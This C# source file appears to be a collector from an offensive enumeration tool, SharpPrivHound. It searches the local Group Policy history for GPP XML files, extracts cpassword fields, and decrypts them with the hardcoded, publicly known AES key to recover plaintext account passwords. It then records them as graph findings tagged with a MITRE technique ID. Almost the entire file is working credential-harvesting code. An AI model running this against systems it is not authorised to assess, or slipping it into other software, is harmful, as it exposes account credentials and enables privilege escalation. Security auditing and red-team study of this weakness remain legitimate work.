using System;
using System.Collections.Generic;
using System.IO;
using System.Security.Cryptography;
using System.Xml;
using SharpPrivHound.Interfaces;
using SharpPrivHound.Utils;

namespace SharpPrivHound.Collectors.InterestingFiles
{
    public class GPPCollector : ICollector
    {
        public string Name => "GPPPasswords";
        public void PrintConsole(GraphBuilder graph) => CollectorConsole.PrintSection(graph, Name);

        public void Execute(GraphBuilder graph)
        {
            Logger.Status("Checking for cached GPP passwords...", "info");
            int count = 0;
            string currentUserId = graph.NewId("user", Environment.UserName);

            var results = GetCachedGPPPassword();

            foreach (var kvp in results)
            {
                string file = kvp.Key;
                var info = kvp.Value;

                string nid = graph.NewId("gpp", file);
                graph.AddNode(nid, new[] { "PHGPPPassword" }, new Dictionary<string, object>
                {
                    { "name", $"GPP:{Path.GetFileName(file)}@{graph.Hostname}" },
                    { "file_path", file },
                    { "username", info["UserName"] },
                    { "new_name", info["NewName"] },
                    { "changed", info["Changed"] },
                    { "hostname", graph.Hostname }
                });

                graph.AddEdge(currentUserId, nid, "PHCanReadGPPPassword", new Dictionary<string, object>
                {
                    { "file_path", file },
                    { "username", info["UserName"] },
                    { "mitre", "T1552.006" },
                    { "severity", "HIGH" }
                });

                string severity = info["cPassword"] != "[BLANK]" ? "CRITICAL" : "MEDIUM";
                string desc = info["cPassword"] != "[BLANK]"
                    ? $"GPP password found for '{info["UserName"]}' in {file} (decrypted)"
                    : $"GPP file with cpassword field found in {file} for '{info["UserName"]}'";

                graph.AddFinding("GPPPassword", severity, desc,
                    $"Credentials for '{info["UserName"]}' recoverable from Group Policy Preferences XML");

                graph.AddExtractedCredential(new Dictionary<string, string>
                {
                    { "source", "GPP" },
                    { "file", file },
                    { "username", info["UserName"] },
                    { "password", info["cPassword"] },
                    { "changed", info["Changed"] }
                });

                count++;
            }

            Logger.Status($"Found {count} cached GPP password(s)", count > 0 ? "finding" : "info");
        }

        private Dictionary<string, Dictionary<string, string>> GetCachedGPPPassword()
        {
            var results = new Dictionary<string, Dictionary<string, string>>();

            try
            {
                string allUsers = Environment.GetEnvironmentVariable("ALLUSERSPROFILE");
                if (string.IsNullOrEmpty(allUsers)) return results;

                if (!allUsers.Contains("ProgramData"))
                    allUsers += "\\Application Data";
                allUsers += "\\Microsoft\\Group Policy\\History";

                if (!Directory.Exists(allUsers)) return results;

                var files = new List<string>();
                try
                {
                    foreach (string f in Directory.GetFiles(allUsers, "*.xml", SearchOption.AllDirectories))
                        files.Add(f);
                }
                catch { }

                foreach (string file in files)
                {
                    if (!(file.Contains("Groups.xml") || file.Contains("Services.xml")
                        || file.Contains("Scheduledtasks.xml") || file.Contains("DataSources.xml")
                        || file.Contains("Printers.xml") || file.Contains("Drives.xml")))
                        continue;

                    try
                    {
                        XmlDocument xmlDoc = new XmlDocument();
                        xmlDoc.Load(file);

                        if (!xmlDoc.InnerXml.Contains("cpassword"))
                            continue;

                        string cPassword = "";
                        string userName = "";
                        string newName = "";
                        string changed = "";

                        ParseGPPXml(file, xmlDoc, ref cPassword, ref userName, ref newName, ref changed);

                        if (string.IsNullOrEmpty(userName)) userName = "[BLANK]";
                        if (string.IsNullOrEmpty(newName)) newName = "[BLANK]";
                        if (string.IsNullOrEmpty(changed)) changed = "[BLANK]";

                        if (!string.IsNullOrEmpty(cPassword))
                        {
                            try { cPassword = DecryptGPP(cPassword); }
                            catch { cPassword = "[ENCRYPTED]"; }
                        }
                        else
                            cPassword = "[BLANK]";

                        results[file] = new Dictionary<string, string>
                        {
                            ["UserName"] = userName,
                            ["NewName"] = newName,
                            ["cPassword"] = cPassword,
                            ["Changed"] = changed
                        };
                    }
                    catch (Exception ex)
                    {
                        Logger.Status($"Error parsing GPP XML {file}: {ex.Message}", "warn");
                    }
                }
            }
            catch (Exception ex)
            {
                Logger.Status($"Error searching for GPP files: {ex.Message}", "warn");
            }
            return results;
        }

        private void ParseGPPXml(string file, XmlDocument xmlDoc,
            ref string cPassword, ref string userName, ref string newName, ref string changed)
        {
            string propsXPath;
            string parentXPath;
            string userAttr;

            if (file.Contains("Groups.xml"))
            {
                propsXPath = "/Groups/User/Properties";
                parentXPath = "/Groups/User";
                userAttr = "userName";
            }
            else if (file.Contains("Services.xml"))
            {
                propsXPath = "/NTServices/NTService/Properties";
                parentXPath = "/NTServices/NTService";
                userAttr = "accountName";
            }
            else if (file.Contains("Scheduledtasks.xml"))
            {
                propsXPath = "/ScheduledTasks/Task/Properties";
                parentXPath = "/ScheduledTasks/Task";
                userAttr = "runAs";
            }
            else if (file.Contains("DataSources.xml"))
            {
                propsXPath = "/DataSources/DataSource/Properties";
                parentXPath = "/DataSources/DataSource";
                userAttr = "username";
            }
            else if (file.Contains("Printers.xml"))
            {
                propsXPath = "/Printers/SharedPrinter/Properties";
                parentXPath = "/Printers/SharedPrinter";
                userAttr = "username";
            }
            else
            {
                propsXPath = "/Drives/Drive/Properties";
                parentXPath = "/Drives/Drive";
                userAttr = "username";
            }

            XmlNode props = xmlDoc.SelectSingleNode(propsXPath);
            XmlNode parent = xmlDoc.SelectSingleNode(parentXPath);

            if (props?.Attributes != null)
            {
                foreach (XmlAttribute attr in props.Attributes)
                {
                    if (attr.Name.Equals("cpassword", StringComparison.OrdinalIgnoreCase))
                        cPassword = attr.Value;
                    if (attr.Name.Equals(userAttr, StringComparison.OrdinalIgnoreCase))
                        userName = attr.Value;
                    if (attr.Name.Equals("newName", StringComparison.OrdinalIgnoreCase))
                        newName = attr.Value;
                }
            }
            else
            {
                // Fallback: XPath didn't match (e.g. namespace issues). Extract via regex on raw XML.
                var xml = xmlDoc.InnerXml;
                var cpMatch = System.Text.RegularExpressions.Regex.Match(xml, @"cpassword=""([^""]*)""", System.Text.RegularExpressions.RegexOptions.IgnoreCase);
                if (cpMatch.Success) cPassword = cpMatch.Groups[1].Value;
                var unMatch = System.Text.RegularExpressions.Regex.Match(xml, @"(?:userName|accountName|runAs|username)=""([^""]*)""", System.Text.RegularExpressions.RegexOptions.IgnoreCase);
                if (unMatch.Success) userName = unMatch.Groups[1].Value;
            }

            if (parent?.Attributes != null)
            {
                foreach (XmlAttribute attr in parent.Attributes)
                {
                    if (attr.Name.Equals("changed", StringComparison.OrdinalIgnoreCase))
                        changed = attr.Value;
                }
            }
            else
            {
                var chMatch = System.Text.RegularExpressions.Regex.Match(xmlDoc.InnerXml, @"changed=""([^""]*)""", System.Text.RegularExpressions.RegexOptions.IgnoreCase);
                if (chMatch.Success) changed = chMatch.Groups[1].Value;
            }
        }

        private static string DecryptGPP(string cPassword)
        {
            int mod = cPassword.Length % 4;
            switch (mod)
            {
                case 1:
                    cPassword = cPassword.Substring(0, cPassword.Length - 1);
                    break;
                case 2:
                case 3:
                    cPassword += new string('=', 4 - mod);
                    break;
            }

            byte[] base64decoded = Convert.FromBase64String(cPassword);

            using (var aes = new AesCryptoServiceProvider())
            {
                byte[] aesKey =
                {
                    0x4e, 0x99, 0x06, 0xe8, 0xfc, 0xb6, 0x6c, 0xc9,
                    0xfa, 0xf4, 0x93, 0x10, 0x62, 0x0f, 0xfe, 0xe8,
                    0xf4, 0x96, 0xe8, 0x06, 0xcc, 0x05, 0x79, 0x90,
                    0x20, 0x9b, 0x09, 0xa4, 0x33, 0xb6, 0x6c, 0x1b
                };
                aes.IV = new byte[aes.IV.Length];
                aes.Key = aesKey;

                using (ICryptoTransform decryptor = aes.CreateDecryptor())
                {
                    byte[] outBlock = decryptor.TransformFinalBlock(base64decoded, 0, base64decoded.Length);
                    return System.Text.Encoding.Unicode.GetString(outBlock);
                }
            }
        }
    }
}
